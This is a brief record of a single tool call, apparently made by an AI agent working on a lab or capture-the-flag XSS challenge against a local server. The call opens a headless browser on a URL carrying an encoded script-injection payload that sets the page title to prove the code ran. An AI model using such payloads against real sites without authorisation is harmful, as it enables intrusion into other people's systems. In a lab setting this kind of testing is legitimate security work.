# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, document.title payload won't block; if success, eval to check title proves XSS execution","directly_call_identifier":"open_headless_nonblocking_xss","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-headless","timeout":15,"url":"http://127.0.0.1:32778/page?name=%5C%22%3Bdocument.title%3D%60%5Cx58%5Cx53%5Cx53%60%2F%2F"}}
```

